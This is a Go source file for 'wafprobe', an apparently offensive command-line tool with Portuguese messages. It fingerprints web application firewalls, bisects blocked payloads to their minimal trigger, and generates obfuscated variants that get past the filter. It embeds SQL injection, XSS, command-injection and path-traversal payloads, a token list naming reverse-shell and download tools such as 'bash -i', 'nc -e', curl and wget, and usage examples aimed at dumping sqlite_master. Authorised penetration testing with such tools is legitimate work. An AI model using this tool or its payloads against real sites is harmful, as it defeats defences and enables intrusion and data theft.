package main

import (
	"bufio"
	"context"
	"crypto/tls"
	"encoding/json"
	"flag"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"os"
	"os/signal"
	"regexp"
	"sort"
	"strings"
	"sync"
	"syscall"
	"time"
)

const (
	toolName = "wafprobe"
	version  = "1.0"
	marker   = "FUZZ"
)

type config struct {
	rawURL   string
	method   string
	body     string
	headers  headerList
	cookie   string
	mode     string
	payload  string
	tpl      string
	class    string
	hit      string
	blockSt  int
	blockStr string
	conc     int
	timeout  time.Duration
	delay    time.Duration
	raw      bool
	insecure bool
	jsonOut  bool
	quiet    bool
	wordlist string
}

type headerList []string

func (h *headerList) String() string { return strings.Join(*h, ",") }
func (h *headerList) Set(v string) error {
	*h = append(*h, v)
	return nil
}

func usage() {
	w := flag.CommandLine.Output()
	fmt.Fprintf(w, "%s %s — mapeia o que um WAF bloqueia e encontra o bypass.\n\n", toolName, version)
	fmt.Fprintf(w, "Uso: %s -u <url com %s> [-mode detect|tokens|bisect|bypass] [flags]\n\n", toolName, marker)
	fmt.Fprintf(w, "O %s marca onde o payload entra: na URL, no corpo (-d) ou num header (-H).\n\n", marker)
	fmt.Fprintln(w, "Modos:")
	fmt.Fprintln(w, "  detect   só calibra o oráculo e diz se existe WAF e como ele se manifesta")
	fmt.Fprintln(w, "  tokens   (padrão) testa um dicionário de tokens e diz quais são bloqueados")
	fmt.Fprintln(w, "  bisect   reduz um payload bloqueado ao menor trecho que ainda dispara o WAF")
	fmt.Fprintln(w, "  bypass   aplica transformações a -payload e reporta as que passam")
	fmt.Fprintln(w, "")
	fmt.Fprintln(w, "Flags:")
	flag.PrintDefaults()
	fmt.Fprintln(w, "")
	fmt.Fprintln(w, "Exemplos:")
	fmt.Fprintf(w, "  # que palavras o WAF derruba no parâmetro de busca?\n")
	fmt.Fprintf(w, "  %s -u 'http://alvo/?search=%s' -mode tokens -class sqli -b 'PHPSESSID=abc'\n\n", toolName, marker)
	fmt.Fprintf(w, "  # por que ESTE payload é bloqueado? (reduz ao gatilho mínimo)\n")
	fmt.Fprintf(w, "  %s -u 'http://alvo/?search=%s' -mode bisect -payload \"a' UNION SELECT group_concat(name) FROM sqlite_master--\"\n\n", toolName, marker)
	fmt.Fprintf(w, "  # achar uma variação que passe E chegue no banco\n")
	fmt.Fprintf(w, "  %s -u 'http://alvo/?search=%s' -mode bypass -payload \"a' or 1=1--\" -hit SQLSTATE\n\n", toolName, marker)
	fmt.Fprintf(w, "  # POST com o payload no corpo, saída NDJSON para o motor\n")
	fmt.Fprintf(w, "  %s -u http://alvo/login -X POST -d 'user=%s&pass=x' -mode tokens -json\n", toolName, marker)
}

func fail(format string, a ...any) {
	fmt.Fprintf(os.Stderr, "erro: "+format+"\n", a...)
	usage()
	os.Exit(2)
}

// failAfterBegin é o fail() para erros descobertos depois de o begin já ter sido
// emitido: fecha o stream NDJSON com o end (ok:false) antes de sair, para não
// deixar o -json com begin sem end.
func failAfterBegin(msg string) {
	fmt.Fprintf(os.Stderr, "erro: %s\n", msg)
	usage()
	emit(map[string]any{"kind": "end", "ok": false, "err": msg, "count": emitCnt,
		"dur_ms": int(time.Since(t0).Milliseconds())})
	os.Exit(2)
}

var (
	emitMu  sync.Mutex
	emitW   *bufio.Writer
	emitOn  bool
	emitCnt int
	t0      time.Time
)

func emit(obj map[string]any) {
	if !emitOn {
		return
	}
	obj["tool"] = toolName
	emitMu.Lock()
	defer emitMu.Unlock()
	b, err := json.Marshal(obj)
	if err != nil {
		return
	}
	emitW.Write(b)
	emitW.WriteByte('\n')
	emitW.Flush()
	if k, _ := obj["kind"].(string); k != "begin" && k != "end" && k != "log" {
		emitCnt++
	}
}

func out(format string, a ...any) {
	if emitOn {
		return
	}
	fmt.Printf(format+"\n", a...)
}

func info(cfg *config, format string, a ...any) {
	if cfg.quiet {
		return
	}
	fmt.Fprintf(os.Stderr, format+"\n", a...)
}

type result struct {
	label   string
	payload string
	status  int
	length  int
	body    string
	ms      int
	err     error
}

type prober struct {
	cfg    *config
	client *http.Client
}

func newProber(cfg *config) *prober {
	tr := &http.Transport{
		Proxy:               http.ProxyFromEnvironment,
		MaxIdleConns:        200,
		MaxIdleConnsPerHost: 200,
		IdleConnTimeout:     30 * time.Second,
		DisableCompression:  false,
		TLSClientConfig:     &tls.Config{InsecureSkipVerify: cfg.insecure},
	}
	return &prober{
		cfg: cfg,
		client: &http.Client{
			Transport: tr,
			Timeout:   cfg.timeout,
			CheckRedirect: func(req *http.Request, via []*http.Request) error {
				return http.ErrUseLastResponse
			},
		},
	}
}

func (p *prober) subst(s, payload string, inURL bool) string {
	v := payload
	if inURL && !p.cfg.raw {
		v = url.QueryEscape(payload)
	}
	return strings.ReplaceAll(s, marker, v)
}

func (p *prober) do(ctx context.Context, payload string) result {
	r := result{payload: payload}
	u := p.subst(p.cfg.rawURL, payload, true)
	var bodyR io.Reader
	if p.cfg.body != "" {
		bodyR = strings.NewReader(p.subst(p.cfg.body, payload, false))
	}
	req, err := http.NewRequestWithContext(ctx, p.cfg.method, u, bodyR)
	if err != nil {
		r.err = err
		return r
	}
	if p.cfg.body != "" && p.cfg.method != http.MethodGet {
		req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	}
	req.Header.Set("User-Agent", "Mozilla/5.0 (X11; Linux x86_64) wafprobe/"+version)
	for _, h := range p.cfg.headers {
		parts := strings.SplitN(h, ":", 2)
		if len(parts) != 2 {
			continue
		}
		req.Header.Set(strings.TrimSpace(parts[0]), p.subst(strings.TrimSpace(parts[1]), payload, false))
	}
	if p.cfg.cookie != "" {
		req.Header.Set("Cookie", p.cfg.cookie)
	}
	t0 := time.Now()
	resp, err := p.client.Do(req)
	if err != nil {
		r.err = err
		r.ms = int(time.Since(t0).Milliseconds())
		return r
	}
	defer resp.Body.Close()
	b, _ := io.ReadAll(io.LimitReader(resp.Body, 512*1024))
	r.ms = int(time.Since(t0).Milliseconds())
	r.status = resp.StatusCode
	r.body = string(b)
	r.length = len(b)
	return r
}

type oracle struct {
	kind        string
	blockStatus int
	blockSubstr string
	baseStatus  int
	baseLen     int
}

func (o *oracle) blocked(r result) bool {
	if r.err != nil {
		return false
	}
	switch o.kind {
	case "status":
		return r.status == o.blockStatus
	case "substr":
		return strings.Contains(r.body, o.blockSubstr)
	}
	return false
}

var blockMarkers = []string{
	"Access Denied", "access denied",
	"Web Application Firewall", "web application firewall",
	"Request Blocked", "request blocked", "Request blocked",
	"blocked by", "Blocked by", "has been blocked",
	"Suspicious request", "suspicious request",
	"mod_security", "ModSecurity", "Mod_Security",
	"Not Acceptable", "406 Not Acceptable",
	"Attack Detected", "attack detected",
	"Cloudflare", "Sorry, you have been blocked",
	"Forbidden by", "WAF", "Security Alert",
	"Incapsula", "Imperva", "Sucuri", "Akamai",
}

var benignPayloads = []string{"wafprobe", "produto", "hcprobe123"}

var hostilePayloads = []string{
	"' OR 1=1--",
	"1 AND 1=1",
	"<script>alert(1)</script>",
	"; cat /etc/passwd",
	"../../../../etc/passwd",
}

func calibrate(ctx context.Context, p *prober, cfg *config) (*oracle, error) {
	o := &oracle{kind: "none"}
	if cfg.blockSt != 0 {
		o.kind, o.blockStatus = "status", cfg.blockSt
	}
	if cfg.blockStr != "" {
		o.kind, o.blockSubstr = "substr", cfg.blockStr
	}

	base := make([]result, 0, len(benignPayloads))
	for _, b := range benignPayloads {
		r := p.do(ctx, b)
		if r.err != nil {
			return nil, fmt.Errorf("linha de base falhou em %q: %w", b, r.err)
		}
		base = append(base, r)
	}
	o.baseStatus, o.baseLen = base[0].status, base[0].length

	if o.kind != "none" {
		return o, nil
	}

	hostile := make([]result, 0, len(hostilePayloads))
	for _, h := range hostilePayloads {
		r := p.do(ctx, h)
		if r.err != nil {
			continue
		}
		hostile = append(hostile, r)
	}
	if len(hostile) == 0 {
		return nil, fmt.Errorf("nenhuma requisição hostil completou")
	}

	stCount := map[int]int{}
	for _, h := range hostile {
		stCount[h.status]++
	}
	baseStatuses := map[int]bool{}
	for _, b := range base {
		baseStatuses[b.status] = true
	}
	for st, n := range stCount {
		if !baseStatuses[st] && n >= 2 {
			o.kind, o.blockStatus = "status", st
			return o, nil
		}
	}

	for _, m := range blockMarkers {
		inBase := false
		for _, b := range base {
			if strings.Contains(b.body, m) {
				inBase = true
				break
			}
		}
		if inBase {
			continue
		}
		hits := 0
		for _, h := range hostile {
			if strings.Contains(h.body, m) {
				hits++
			}
		}
		if hits >= 2 {
			o.kind, o.blockSubstr = "substr", m
			return o, nil
		}
	}
	return o, nil
}

type token struct {
	class string
	value string
}

var tokenDict = []token{
	{"sqli", "'"}, {"sqli", "\""}, {"sqli", "--"}, {"sqli", "#"}, {"sqli", "/*"}, {"sqli", "*/"},
	{"sqli", ";"}, {"sqli", "||"}, {"sqli", "&&"}, {"sqli", "1=1"}, {"sqli", "0x41"},
	{"sqli", "or"}, {"sqli", "and"}, {"sqli", "not"}, {"sqli", "union"}, {"sqli", "select"},
	{"sqli", "from"}, {"sqli", "where"}, {"sqli", "order by"}, {"sqli", "group by"},
	{"sqli", "having"}, {"sqli", "limit"}, {"sqli", "offset"}, {"sqli", "like"},
	{"sqli", "insert"}, {"sqli", "update"}, {"sqli", "delete"}, {"sqli", "drop"},
	{"sqli", "exec"}, {"sqli", "case when"}, {"sqli", "exists"},
	{"sqli", "information_schema"}, {"sqli", "sqlite_master"}, {"sqli", "pg_catalog"},
	{"sqli", "sys.tables"}, {"sqli", "group_concat("}, {"sqli", "concat("}, {"sqli", "concat_ws("},
	{"sqli", "substr("}, {"sqli", "substring("}, {"sqli", "ascii("}, {"sqli", "char("},
	{"sqli", "hex("}, {"sqli", "cast("}, {"sqli", "convert("}, {"sqli", "load_file("},
	{"sqli", "into outfile"}, {"sqli", "sleep("}, {"sqli", "benchmark("}, {"sqli", "pg_sleep("},
	{"sqli", "waitfor delay"}, {"sqli", "randomblob("}, {"sqli", "@@version"}, {"sqli", "version()"},
	{"sqli", "database()"}, {"sqli", "user()"}, {"sqli", "current_user"},
	{"xss", "<script>"}, {"xss", "</script>"}, {"xss", "<img"}, {"xss", "<svg"}, {"xss", "<iframe"},
	{"xss", "<body"}, {"xss", "onerror="}, {"xss", "onload="}, {"xss", "onfocus="},
	{"xss", "javascript:"}, {"xss", "alert("}, {"xss", "prompt("}, {"xss", "eval("},
	{"xss", "document.cookie"}, {"xss", "fetch("}, {"xss", "String.fromCharCode"},
	{"xss", "srcdoc="}, {"xss", "<style"}, {"xss", "expression("},
	{"cmdi", ";id"}, {"cmdi", "|id"}, {"cmdi", "`id`"}, {"cmdi", "$(id)"}, {"cmdi", "&&id"},
	{"cmdi", "/bin/sh"}, {"cmdi", "/bin/bash"}, {"cmdi", "bash -i"}, {"cmdi", "nc -e"},
	{"cmdi", "curl "}, {"cmdi", "wget "}, {"cmdi", "python -c"}, {"cmdi", "%0aid"},
	{"lfi", "../"}, {"lfi", "..%2f"}, {"lfi", "....//"}, {"lfi", "..\\"},
	{"lfi", "/etc/passwd"}, {"lfi", "c:\\windows\\win.ini"},
	{"lfi", "php://filter"}, {"lfi", "data://"}, {"lfi", "file://"}, {"lfi", "expect://"},
	{"lfi", "zip://"}, {"lfi", "%00"},
	{"ssti", "{{7*7}}"}, {"ssti", "${7*7}"}, {"ssti", "<%= 7*7 %>"}, {"ssti", "#{7*7}"},
	{"ssti", "{%"}, {"ssti", "__class__"}, {"ssti", "__globals__"}, {"ssti", "__import__"},
	{"ssti", "T(java.lang.Runtime)"},
	{"xxe", "<!ENTITY"}, {"xxe", "<!DOCTYPE"}, {"xxe", "SYSTEM \"file:"},
	{"nosql", "$ne"}, {"nosql", "$gt"}, {"nosql", "$regex"}, {"nosql", "$where"},
}

type transform struct {
	name string
	fn   func(string) string
}

var sqlKeywords = []string{
	"UNION", "SELECT", "FROM", "WHERE", "ORDER", "GROUP", "BY", "HAVING", "AND", "OR",
	"INSERT", "UPDATE", "DELETE", "DROP", "LIMIT", "OFFSET", "LIKE", "NOT", "NULL",
	"CONCAT", "GROUP_CONCAT", "SUBSTR", "SUBSTRING", "ASCII", "CHAR", "CAST", "SLEEP",
	"INFORMATION_SCHEMA", "SQLITE_MASTER", "EXEC", "CASE", "WHEN", "THEN", "END", "IN",
}

var wordRe = regexp.MustCompile(`[A-Za-z_][A-Za-z0-9_]*`)

func mapWords(s string, f func(word string) string) string {
	return wordRe.ReplaceAllStringFunc(s, func(w string) string {
		up := strings.ToUpper(w)
		for _, k := range sqlKeywords {
			if up == k {
				return f(w)
			}
		}
		return w
	})
}

func altCase(s string) string {
	var b strings.Builder
	upper := true
	for _, r := range s {
		if r >= 'a' && r <= 'z' || r >= 'A' && r <= 'Z' {
			if upper {
				b.WriteString(strings.ToUpper(string(r)))
			} else {
				b.WriteString(strings.ToLower(string(r)))
			}
			upper = !upper
			continue
		}
		b.WriteRune(r)
	}
	return b.String()
}

func replaceSpaces(with string) func(string) string {
	return func(s string) string { return strings.ReplaceAll(s, " ", with) }
}

func splitKeyword(s string) string {
	return mapWords(s, func(w string) string {
		if len(w) < 4 {
			return w
		}
		m := len(w) / 2
		return w[:m] + "/**/" + w[m:]
	})
}

func doubleKeyword(s string) string {
	return mapWords(s, func(w string) string {
		if len(w) < 4 {
			return w
		}
		m := len(w) / 2
		return w[:m] + w + w[m:]
	})
}

func versionComment(s string) string {
	return mapWords(s, func(w string) string { return "/*!50000" + w + "*/" })
}

func urlEncodeAll(s string) string {
	var b strings.Builder
	for i := 0; i < len(s); i++ {
		fmt.Fprintf(&b, "%%%02X", s[i])
	}
	return b.String()
}

func urlEncodeWords(s string) string {
	return mapWords(s, func(w string) string { return urlEncodeAll(w) })
}

func doubleURLEncode(s string) string {
	single := urlEncodeAll(s)
	return strings.ReplaceAll(single, "%", "%25")
}

func encodeQuote(rep string) func(string) string {
	return func(s string) string {
		s = strings.ReplaceAll(s, "'", rep)
		return s
	}
}

func stripSpaceAroundOps(s string) string {
	for _, op := range []string{"=", ",", "(", ")", "<", ">", "|"} {
		s = strings.ReplaceAll(s, " "+op, op)
		s = strings.ReplaceAll(s, op+" ", op)
	}
	return s
}

func commentTerminator(s string) string {
	if strings.HasSuffix(s, "--") {
		return strings.TrimSuffix(s, "--") + "#"
	}
	if strings.HasSuffix(s, "#") {
		return strings.TrimSuffix(s, "#") + "-- -"
	}
	return s + "-- -"
}

func fullwidthNFKC(s string) string {
	var b strings.Builder
	for _, r := range s {
		if r >= '!' && r <= '~' {
			b.WriteRune(r - 0x21 + 0xFF01)
		} else {
			b.WriteRune(r)
		}
	}
	return b.String()
}

func buildTransforms() []transform {
	base := []transform{
		{"case-alt", altCase},
		{"case-upper", strings.ToUpper},
		{"case-lower", strings.ToLower},
		{"ws-comment", replaceSpaces("/**/")},
		{"ws-tab", replaceSpaces("\t")},
		{"ws-newline", replaceSpaces("\n")},
		{"ws-cr", replaceSpaces("\r")},
		{"ws-formfeed", replaceSpaces("\f")},
		{"ws-vtab", replaceSpaces("\v")},
		{"ws-multi", replaceSpaces("  ")},
		{"ws-strip-ops", stripSpaceAroundOps},
		{"kw-split-comment", splitKeyword},
		{"kw-double", doubleKeyword},
		{"kw-version-comment", versionComment},
		{"kw-url-encode", urlEncodeWords},
		{"url-encode-all", urlEncodeAll},
		{"url-double-encode", doubleURLEncode},
		{"quote-overlong", encodeQuote("%C0%A7")},
		{"quote-unicode", encodeQuote("%u0027")},
		{"quote-double", encodeQuote("''")},
		{"comment-terminator", commentTerminator},
		{"fullwidth-nfkc", fullwidthNFKC},
	}
	combos := []struct {
		a, b int
	}{{0, 3}, {0, 4}, {0, 5}, {11, 3}, {12, 0}, {13, 3}, {1, 3}, {2, 5}}
	for _, c := range combos {
		fa, fb := base[c.a], base[c.b]
		base = append(base, transform{
			name: fa.name + "+" + fb.name,
			fn:   func(s string) string { return fb.fn(fa.fn(s)) },
		})
	}
	return base
}

type job struct {
	label   string
	payload string
	class   string
}

func runPool(ctx context.Context, p *prober, cfg *config, jobs []job, onResult func(job, result)) {
	ch := make(chan job)
	var wg sync.WaitGroup
	for i := 0; i < cfg.conc; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for j := range ch {
				if ctx.Err() != nil {
					return
				}
				r := p.do(ctx, j.payload)
				r.label = j.label
				onResult(j, r)
				if cfg.delay > 0 {
					time.Sleep(cfg.delay)
				}
			}
		}()
	}
	for _, j := range jobs {
		select {
		case <-ctx.Done():
			close(ch)
			wg.Wait()
			return
		case ch <- j:
		}
	}
	close(ch)
	wg.Wait()
}

func modeTokens(ctx context.Context, p *prober, cfg *config, o *oracle) int {
	var jobs []job
	if cfg.wordlist != "" {
		f, err := os.Open(cfg.wordlist)
		if err != nil {
			fmt.Fprintf(os.Stderr, "erro: wordlist: %v\n", err)
			return 0
		}
		defer f.Close()
		sc := bufio.NewScanner(f)
		sc.Buffer(make([]byte, 1024*1024), 1024*1024)
		for sc.Scan() {
			t := sc.Text()
			if strings.TrimSpace(t) == "" {
				continue
			}
			jobs = append(jobs, job{label: t, payload: strings.ReplaceAll(cfg.tpl, "TOKEN", t), class: "custom"})
		}
	} else {
		for _, t := range tokenDict {
			if cfg.class != "" && cfg.class != "all" && !strings.Contains(cfg.class, t.class) {
				continue
			}
			jobs = append(jobs, job{label: t.value, payload: strings.ReplaceAll(cfg.tpl, "TOKEN", t.value), class: t.class})
		}
	}
	info(cfg, "[*] %d token(s), %d workers", len(jobs), cfg.conc)

	var mu sync.Mutex
	blockedByClass := map[string][]string{}
	allowed := 0
	runPool(ctx, p, cfg, jobs, func(j job, r result) {
		if r.err != nil {
			return
		}
		b := o.blocked(r)
		mu.Lock()
		if b {
			blockedByClass[j.class] = append(blockedByClass[j.class], j.label)
		} else {
			allowed++
		}
		mu.Unlock()
		emit(map[string]any{
			"kind": "wafcheck", "token": j.label, "class": j.class,
			"payload": j.payload, "blocked": b, "status": r.status, "len": r.length, "ms": r.ms,
		})
		if b {
			out("BLOQUEADO  [%-6s] %s", j.class, j.label)
		}
	})

	total := 0
	classes := make([]string, 0, len(blockedByClass))
	for c := range blockedByClass {
		classes = append(classes, c)
		total += len(blockedByClass[c])
	}
	sort.Strings(classes)
	out("")
	out("=== resumo ===")
	for _, c := range classes {
		sort.Strings(blockedByClass[c])
		out("%-6s bloqueia: %s", c, strings.Join(blockedByClass[c], ", "))
	}
	out("%d bloqueado(s), %d liberado(s)", total, allowed)
	if total > 0 {
		var all []string
		for _, c := range classes {
			all = append(all, blockedByClass[c]...)
		}
		emit(map[string]any{
			"kind": "finding", "ftype": "waf-tokens-bloqueados", "sev": "info",
			"title":  fmt.Sprintf("WAF bloqueia %d token(s) em %s", total, cfg.rawURL),
			"detail": "bloqueados: " + strings.Join(all, ", "),
			"url":    cfg.rawURL, "alvo": strings.Join(all, ","),
		})
	}
	return total
}

func modeBisect(ctx context.Context, p *prober, cfg *config, o *oracle) int {
	if cfg.payload == "" {
		failAfterBegin("-mode bisect exige -payload")
	}
	still := func(s string) bool {
		if strings.TrimSpace(s) == "" {
			return false
		}
		return o.blocked(p.do(ctx, s))
	}
	if !still(cfg.payload) {
		out("o payload NÃO é bloqueado — nada a reduzir")
		emit(map[string]any{"kind": "log", "lvl": "warn", "msg": "payload não bloqueado"})
		return 0
	}

	reduce := func(parts []string, sep string) []string {
		n := 2
		for len(parts) >= 2 {
			chunk := (len(parts) + n - 1) / n
			removed := false
			for i := 0; i < len(parts); i += chunk {
				end := i + chunk
				if end > len(parts) {
					end = len(parts)
				}
				cand := append(append([]string{}, parts[:i]...), parts[end:]...)
				if len(cand) == 0 {
					continue
				}
				if ctx.Err() != nil {
					return parts
				}
				if still(strings.Join(cand, sep)) {
					parts = cand
					n = max(n-1, 2)
					removed = true
					break
				}
			}
			if !removed {
				if n >= len(parts) {
					break
				}
				n = min(n*2, len(parts))
			}
		}
		return parts
	}

	words := reduce(strings.Fields(cfg.payload), " ")
	cur := strings.Join(words, " ")
	info(cfg, "[*] após redução por palavra: %q", cur)

	chars := make([]string, 0, len(cur))
	for _, r := range cur {
		chars = append(chars, string(r))
	}
	chars = reduce(chars, "")
	minimal := strings.Join(chars, "")
	if !still(minimal) {
		minimal = cur
	}

	out("gatilho mínimo: %q", minimal)
	emit(map[string]any{
		"kind": "wafblock", "payload": cfg.payload, "trigger": minimal,
	})
	emit(map[string]any{
		"kind": "finding", "ftype": "waf-gatilho", "sev": "info",
		"title": "gatilho mínimo do WAF: " + minimal, "url": cfg.rawURL, "alvo": minimal,
		"detail": fmt.Sprintf("payload original: %s", cfg.payload),
	})
	return 1
}

func modeBypass(ctx context.Context, p *prober, cfg *config, o *oracle) int {
	if cfg.payload == "" {
		failAfterBegin("-mode bypass exige -payload")
	}
	orig := p.do(ctx, cfg.payload)
	if !o.blocked(orig) {
		out("o payload original JÁ passa (status %d) — nada a contornar", orig.status)
		return 0
	}
	trs := buildTransforms()
	jobs := make([]job, 0, len(trs))
	seen := map[string]bool{cfg.payload: true}
	for _, t := range trs {
		v := t.fn(cfg.payload)
		if v == "" || seen[v] {
			continue
		}
		seen[v] = true
		jobs = append(jobs, job{label: t.name, payload: v, class: "bypass"})
	}
	info(cfg, "[*] %d transformação(ões)", len(jobs))

	type hit struct {
		name, payload string
		status, ln    int
		reached       bool
	}
	var mu sync.Mutex
	var hits []hit
	runPool(ctx, p, cfg, jobs, func(j job, r result) {
		if r.err != nil {
			return
		}
		if o.blocked(r) {
			emit(map[string]any{"kind": "wafcheck", "token": j.label, "class": "bypass",
				"payload": j.payload, "blocked": true, "status": r.status, "len": r.length, "ms": r.ms})
			return
		}
		reached := cfg.hit != "" && strings.Contains(r.body, cfg.hit)
		mu.Lock()
		hits = append(hits, hit{j.label, j.payload, r.status, r.length, reached})
		mu.Unlock()
		emit(map[string]any{"kind": "wafbypass", "transform": j.label, "payload": j.payload,
			"status": r.status, "len": r.length, "ms": r.ms, "reached": reached})
	})

	sort.Slice(hits, func(i, j int) bool {
		if hits[i].reached != hits[j].reached {
			return hits[i].reached
		}
		return hits[i].name < hits[j].name
	})
	if len(hits) == 0 {
		out("nenhuma transformação passou pelo WAF")
		return 0
	}
	out("=== passaram pelo WAF ===")
	for _, h := range hits {
		flag := ""
		if cfg.hit != "" {
			if h.reached {
				flag = "  [chegou no back-end]"
			} else {
				flag = "  [passou, mas sem sinal do back-end]"
			}
		}
		out("%-24s status=%d len=%d%s", h.name, h.status, h.ln, flag)
		out("    %s", h.payload)
	}
	best := hits[0]
	sev := "info"
	if best.reached {
		sev = "high"
	}
	emit(map[string]any{
		"kind": "finding", "ftype": "waf-bypass", "sev": sev,
		"title": "bypass de WAF por " + best.name, "url": cfg.rawURL, "alvo": best.payload,
		"detail": fmt.Sprintf("%d de %d transformações passaram; melhor: %s", len(hits), len(jobs), best.name),
		"cmds":   []string{fmt.Sprintf("curl -s -G --data-urlencode %q %q", "payload="+best.payload, cfg.rawURL)},
	})
	return len(hits)
}

func max(a, b int) int {
	if a > b {
		return a
	}
	return b
}
func min(a, b int) int {
	if a < b {
		return a
	}
	return b
}

func main() {
	cfg := &config{}
	flag.Usage = usage
	flag.StringVar(&cfg.rawURL, "u", "", "URL alvo, com "+marker+" onde o payload entra (obrigatório)")
	flag.StringVar(&cfg.method, "X", "GET", "método HTTP")
	flag.StringVar(&cfg.body, "d", "", "corpo da requisição (pode conter "+marker+")")
	flag.Var(&cfg.headers, "H", "header extra 'Nome: valor' (repetível; pode conter "+marker+")")
	flag.StringVar(&cfg.cookie, "b", "", "cookie da sessão, ex 'PHPSESSID=abc'")
	flag.StringVar(&cfg.mode, "mode", "tokens", "detect | tokens | bisect | bypass")
	flag.StringVar(&cfg.payload, "payload", "", "payload para bisect/bypass")
	flag.StringVar(&cfg.tpl, "tpl", "TOKEN", "molde do teste de token; TOKEN é substituído (ex: \"a' TOKEN--\")")
	flag.StringVar(&cfg.class, "class", "all", "classes de token: sqli,xss,cmdi,lfi,ssti,xxe,nosql ou all")
	flag.StringVar(&cfg.hit, "hit", "", "texto que prova que o payload chegou no back-end (ex: SQLSTATE)")
	flag.IntVar(&cfg.blockSt, "block-code", 0, "força o oráculo: status de bloqueio (ex 403)")
	flag.StringVar(&cfg.blockStr, "block-str", "", "força o oráculo: texto presente na página de bloqueio")
	flag.IntVar(&cfg.conc, "c", 20, "requisições concorrentes")
	flag.DurationVar(&cfg.timeout, "timeout", 12*time.Second, "timeout por requisição")
	flag.DurationVar(&cfg.delay, "delay", 0, "pausa após cada requisição (evita rate limit)")
	flag.BoolVar(&cfg.raw, "raw", false, "não escapar o payload na URL")
	flag.BoolVar(&cfg.insecure, "k", false, "ignorar certificado TLS inválido")
	flag.BoolVar(&cfg.jsonOut, "json", false, "emitir NDJSON em stdout (contrato EVENTOS.md)")
	flag.BoolVar(&cfg.quiet, "q", false, "silenciar progresso no stderr")
	flag.StringVar(&cfg.wordlist, "w", "", "wordlist de tokens (um por linha) no lugar do dicionário")
	flag.Parse()

	if cfg.rawURL == "" {
		fail("-u é obrigatório")
	}
	if !strings.Contains(cfg.rawURL, marker) && !strings.Contains(cfg.body, marker) &&
		!strings.Contains(strings.Join(cfg.headers, "|"), marker) {
		fail("o marcador %s precisa aparecer na URL, no corpo (-d) ou num header (-H)", marker)
	}
	if _, err := url.Parse(strings.ReplaceAll(cfg.rawURL, marker, "x")); err != nil {
		fail("URL inválida: %v", err)
	}
	switch cfg.mode {
	case "detect", "tokens", "bisect", "bypass":
	default:
		fail("-mode inválido: %s", cfg.mode)
	}
	if cfg.conc < 1 {
		cfg.conc = 1
	}
	cfg.method = strings.ToUpper(cfg.method)

	emitOn = cfg.jsonOut
	if emitOn {
		emitW = bufio.NewWriter(os.Stdout)
		defer emitW.Flush()
	}

	ctx, stop := signal.NotifyContext(context.Background(), os.Interrupt, syscall.SIGTERM)
	defer stop()

	t0 = time.Now()
	emit(map[string]any{"kind": "begin", "v": 1, "argv": os.Args[1:], "start": t0.UTC().Format(time.RFC3339)})

	p := newProber(cfg)
	info(cfg, "%s %s :: %s :: calibrando oráculo", toolName, version, cfg.rawURL)
	o, err := calibrate(ctx, p, cfg)
	if err != nil {
		fmt.Fprintf(os.Stderr, "erro: %v\n", err)
		emit(map[string]any{"kind": "end", "ok": false, "err": err.Error(), "count": emitCnt,
			"dur_ms": int(time.Since(t0).Milliseconds())})
		os.Exit(1)
	}

	switch o.kind {
	case "status":
		out("WAF detectado: bloqueio responde HTTP %d (base %d)", o.blockStatus, o.baseStatus)
		emit(map[string]any{"kind": "finding", "ftype": "waf-presente", "sev": "info",
			"title": fmt.Sprintf("WAF responde %d a payload hostil", o.blockStatus), "url": cfg.rawURL,
			"detail": fmt.Sprintf("oráculo=status base=%d bloqueio=%d", o.baseStatus, o.blockStatus)})
	case "substr":
		out("WAF detectado: página de bloqueio contém %q", o.blockSubstr)
		emit(map[string]any{"kind": "finding", "ftype": "waf-presente", "sev": "info",
			"title": "WAF com página de bloqueio detectada", "url": cfg.rawURL,
			"detail": "oráculo=substr marcador=" + o.blockSubstr})
	default:
		out("nenhum WAF detectado (payload hostil e benigno respondem igual)")
		if cfg.mode != "detect" {
			out("sem oráculo não há o que classificar — use -block-code/-block-str se souber o sinal")
		}
	}

	n := 0
	if o.kind != "none" {
		switch cfg.mode {
		case "tokens":
			n = modeTokens(ctx, p, cfg, o)
		case "bisect":
			n = modeBisect(ctx, p, cfg, o)
		case "bypass":
			n = modeBypass(ctx, p, cfg, o)
		}
	}

	emit(map[string]any{"kind": "end", "ok": true, "count": emitCnt,
		"dur_ms": int(time.Since(t0).Milliseconds())})
	info(cfg, "[*] fim em %s (%d resultado(s))", time.Since(t0).Round(time.Millisecond), n)
}
